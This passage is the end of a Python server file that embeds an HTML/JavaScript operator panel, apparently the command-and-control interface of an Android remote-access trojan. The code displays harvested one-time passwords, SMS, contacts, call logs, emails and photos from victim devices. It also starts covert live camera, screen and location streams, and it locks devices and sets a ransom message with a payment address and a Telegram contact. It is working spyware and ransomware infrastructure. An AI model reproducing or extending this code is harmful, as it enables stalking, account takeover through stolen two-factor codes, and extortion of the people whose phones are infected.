    if(cmd.startsWith('live_')){ if(m.device_id === deviceId) handleLiveFrame(cmd, m.result || {}); return; }
    renderResult(cmd, m.result, m.device_id); return;
  }
  if(t === 'error'){ pushLog('system', m.msg || 'error'); return; }
}

function renderDevices(){
  const sel = $('deviceSelect');
  const ids = Object.keys(devices);
  if(!deviceId && ids.length) deviceId = ids[0];
  if(deviceId && !devices[deviceId]) deviceId = ids.length ? ids[0] : '';
  sel.innerHTML = ids.length
    ? ids.map(id => '<option value="' + esc(id) + '"' + (id === deviceId ? ' selected' : '') + '>' + esc(devices[id].name) + ' — ' + esc(id) + '</option>').join('')
    : '<option value="">— no devices —</option>';
  const st = $('devStatus');
  if(deviceId){ st.textContent = '● ' + (devices[deviceId].name || deviceId) + ' online'; st.className = 'status online'; }
  else { st.textContent = '● no device'; st.className = 'status offline'; }
  refreshLock();
}
$('deviceSelect').onchange = (e) => { deviceId = e.target.value; refreshLock(); };

function pushLog(tag, text){
  const log = $('log');
  const d = document.createElement('div');
  d.className = 'entry';
  d.innerHTML = '<div class="cmd-head">' + esc(tag) + '</div><div class="ok">' + esc(text) + '</div>';
  log.appendChild(d);
  log.scrollTop = log.scrollHeight;
}

function renderResult(cmd, result, devId){
  const log = $('log');
  const d = document.createElement('div');
  d.className = 'entry';
  let inner = '';
  if(result === null || result === undefined){ inner = '<div class="ok">(no data)</div>'; }
  else if(typeof result === 'string'){ inner = '<div class="ok">' + esc(result) + '</div>'; }
  else if(Array.isArray(result)){ inner = renderArray(result); }
  else if(typeof result === 'object'){
    if(result.image_base64){ inner = '<img class="res-img" src="data:image/jpeg;base64,' + result.image_base64 + '">'; }
    else if(result.audio_base64){ inner = '<audio controls src="data:audio/mp4;base64,' + result.audio_base64 + '"></audio>'; }
    else if(result.error){ inner = '<div class="err">' + esc(result.error) + '</div>'; }
    else if(result.photos && Array.isArray(result.photos)){
      inner = '<div class="gallery">' + result.photos.map(p => p.thumb ? '<div class="photo-item"><img src="data:image/jpeg;base64,' + p.thumb + '"><small>' + esc(p.name||'') + '</small></div>' : '').join('') + '</div>';
      if(!result.photos.length) inner = '<div class="ok">(no photos)</div>';
    }
    else if(result.emails && Array.isArray(result.emails)){
      inner = result.emails.length ? result.emails.map(e => '<div class="item"><strong>' + esc(e.subject||'') + '</strong><br>' + esc(e.from||'') + '<small>' + esc((e.preview||'').slice(0,300)) + '</small></div>').join('') : '<div class="ok">(no emails)</div>';
    }
    else { inner = '<pre class="json">' + esc(JSON.stringify(result, null, 2)) + '</pre>'; }
  }
  else { inner = '<div class="ok">' + esc(String(result)) + '</div>'; }
  d.innerHTML = '<div class="cmd-head">' + esc(cmd || 'result') + '</div>' + inner;
  log.appendChild(d);
  log.scrollTop = log.scrollHeight;
  while(log.children.length > 300) log.removeChild(log.firstChild);
}

function renderArray(arr){
  if(!arr.length) return '<div class="ok">(empty)</div>';
  return arr.slice(0, 200).map(x => {
    if(x && typeof x === 'object'){
      if(x.otp) return '<div class="item"><strong>' + esc(x.app||'') + '</strong><span class="otp-val">' + esc(x.otp) + '</span><small>' + esc(x.iso||'') + ' — ' + esc((x.raw||'').slice(0,140)) + '</small></div>';
      if(x.name && (x.phones || x.emails)) return '<div class="item"><strong>' + esc(x.name) + '</strong><small>' + esc(x.phones || '') + (x.emails ? ' · ' + esc(x.emails) : '') + '</small></div>';
      if(x.from !== undefined || x.body !== undefined) return '<div class="item"><strong>' + esc(x.from||x.number||'') + '</strong><small>' + esc((x.body||'').slice(0,300)) + '</small></div>';
      if(x.number !== undefined) return '<div class="item"><strong>' + esc(x.number) + '</strong><small>type ' + esc(x.type||'') + ' · ' + esc(x.duration||'') + 's</small></div>';
      if(x.package !== undefined) return '<div class="item"><strong>' + esc(x.label||'') + '</strong><small>' + esc(x.package) + '</small></div>';
      if(x.text !== undefined) return '<div class="item"><strong>' + esc(x.app||x.pkg||'') + '</strong><small>' + esc((x.text||'').slice(0,300)) + '</small></div>';
      return '<div class="item">' + esc(JSON.stringify(x)) + '</div>';
    }
    return '<div class="item">' + esc(String(x)) + '</div>';
  }).join('');
}

function refreshLock(){
  const st = locks[deviceId];
  const on = !!(st && st.locked);
  const m = $('lockModal');
  if(on){
    if(!m.classList.contains('on')){ m.classList.add('on'); $('lockErr').textContent = ''; $('lockPw').value = ''; setTimeout(() => { try { $('lockPw').focus(); } catch(e){} }, 30); }
  } else {
    m.classList.remove('on'); $('lockPw').value = ''; $('lockErr').textContent = '';
  }
}

$('lockUnlockBtn').onclick = async () => {
  const pw = $('lockPw').value;
  const err = $('lockErr'); err.textContent = '';
  if(!pw){ err.textContent = 'Enter password'; return; }
  try {
    const r = await fetch('/api/lock/verify', { method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({device_id:deviceId, password:pw}) });
    const j = await r.json();
    if(j.valid){
      locks[deviceId] = {locked:false};
      $('lockModal').classList.remove('on');
      $('lockPw').value = '';
      send('unlock');
      await fetch('/api/lock/clear', { method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({device_id:deviceId}) });
    } else { err.textContent = 'Wrong password'; $('lockPw').value = ''; }
  } catch(e){ err.textContent = 'Server error'; }
};

document.addEventListener('keydown', (e) => {
  if(e.key === 'Escape' && $('lockModal').classList.contains('on')) e.preventDefault();
});

$('lockBtn').onclick = () => { $('lockSetModal').classList.add('on'); $('setPw').focus(); };
$('setPwOk').onclick = () => { const pw = $('setPw').value.trim() || '123'; send('lock', {password: pw}); $('lockSetModal').classList.remove('on'); };

$('ransomBtn').onclick = () => { $('ransomModal').classList.add('on'); };
$('ransomSave').onclick = () => { send('set_ransom_msg', {msg: $('rMsg').value, addr: $('rAddr').value, tg: $('rTg').value}); $('ransomModal').classList.remove('on'); };

$('speakOk').onclick = () => {
  const t = $('speakText').value.trim();
  if(!t) return;
  send('speak', {text: t});
  $('speakModal').classList.remove('on');
  $('speakText').value = '';
};
$('appOk').onclick = () => {
  const p = $('appPkg').value.trim();
  if(!p) return;
  send('open_app', {package: p});
  $('appModal').classList.remove('on');
  $('appPkg').value = '';
};
$('toastOk').onclick = () => {
  const t = $('toastText').value.trim();
  if(!t) return;
  send('show_toast', {text: t});
  $('toastModal').classList.remove('on');
  $('toastText').value = '';
};
$('projOk').onclick = () => { send('request_projection'); $('projModal').classList.remove('on'); };

function startLive(kind, extra){
  if(!deviceId) return;
  liveKind = kind;
  $('liveTitle').textContent = kind === 'cam' ? 'Live Camera' : (kind === 'screen' ? 'Live Screen' : 'Live Location');
  $('livePlaceholder').style.display = 'block';
  $('livePlaceholder').textContent = 'Waiting for frames…';
  $('liveImg').style.display = 'none';
  $('liveText').style.display = 'none';
  $('liveText').textContent = '';
  $('liveStat').textContent = '';
  $('liveModal').classList.add('on');
  const args = Object.assign({duration: 180, interval: 1}, extra || {});
  send(kind === 'cam' ? 'live_cam_start' : (kind === 'screen' ? 'live_screen_start' : 'live_location_start'), args);
}

function stopLive(){
  if(!liveKind) return;
  const k = liveKind; liveKind = null;
  send(k === 'cam' ? 'live_cam_stop' : (k === 'screen' ? 'live_screen_stop' : 'live_location_stop'));
  $('livePlaceholder').style.display = 'block';
  $('livePlaceholder').textContent = 'Stopped';
  $('liveStat').textContent = 'stopped';
}

function handleLiveFrame(cmd, r){
  if(cmd === 'live_cam_frame' || cmd === 'live_screen_frame'){
    if(r.image_base64){
      $('liveImg').src = 'data:image/jpeg;base64,' + r.image_base64;
      $('liveImg').style.display = 'block';
      $('livePlaceholder').style.display = 'none';
      $('liveStat').textContent = 'streaming · ' + (r.size || 0) + ' bytes';
    } else if(r.error){
      $('livePlaceholder').style.display = 'block';
      $('livePlaceholder').textContent = 'error: ' + r.error;
      $('liveStat').textContent = 'error';
    }
    return;
  }
  if(cmd === 'live_location_frame'){
    $('liveText').style.display = 'block';
    $('livePlaceholder').style.display = 'none';
    const line = r.error ? ('error: ' + r.error) : (r.lat + ', ' + r.lon + '  ±' + (r.accuracy||0) + 'm  ' + (r.maps_url||'') + '\n');
    $('liveText').textContent += line;
    $('liveText').scrollTop = $('liveText').scrollHeight;
    $('liveStat').textContent = 'live location';
  }
}

$('liveStopBtn').onclick = stopLive;
$('liveCloseBtn').onclick = () => { stopLive(); $('liveModal').classList.remove('on'); };

$('logoutBtn').onclick = () => {
  try { ws && ws.close(); } catch(e){}
  key = ''; deviceId = '';
  $('authOverlay').style.display = 'flex';
  $('keyInput').value = '';
  $('log').innerHTML = '';
  $('deviceSelect').innerHTML = '<option value="">— no devices —</option>';
  $('devStatus').textContent = '';
  $('lockModal').classList.remove('on');
};

$('authBtn').onclick = doAuth;
$('keyInput').addEventListener('keydown', (e) => { if(e.key === 'Enter') doAuth(); });
</script>
</body></html>"""

@app.get("/", response_class=HTMLResponse)
async def panel():
    return HTMLResponse(PANEL_HTML, headers={"Cache-Control": "no-store"})

if __name__ == "__main__":
    print("Khan AI panel on http://%s:8000" % lan_ip())
    uvicorn.run(app, host="0.0.0.0", port=int(os.environ.get("PORT", "8000")))